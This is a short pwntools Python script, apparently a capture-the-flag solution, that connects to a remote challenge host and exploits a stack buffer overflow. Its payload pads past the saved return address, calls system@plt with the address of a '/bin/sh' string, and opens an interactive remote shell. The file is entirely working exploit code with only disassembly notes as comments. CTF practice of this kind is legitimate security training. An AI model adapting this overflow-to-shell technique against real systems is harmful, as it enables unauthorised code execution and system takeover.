from pwn import *
context(log_level = 'debug')

q = remote("node5.anna.nssctf.cn", "29956")

# _system	.plt	08048390	00000006	00000000	00000004	R	.	.	.	.	.	.	T	.	.
# .data:0804A024 str             db '/bin/sh',0
# shell	.text	0000080F	00000019	0000000C		R	.	.	.	.	.	B	.	.	.
payload = b'a' * (0x4 + 0x28) + p32(0x8048390) + p32(1) + p32(0x804A024)
q.sendline(payload)
q.interactive()
q.recvall()
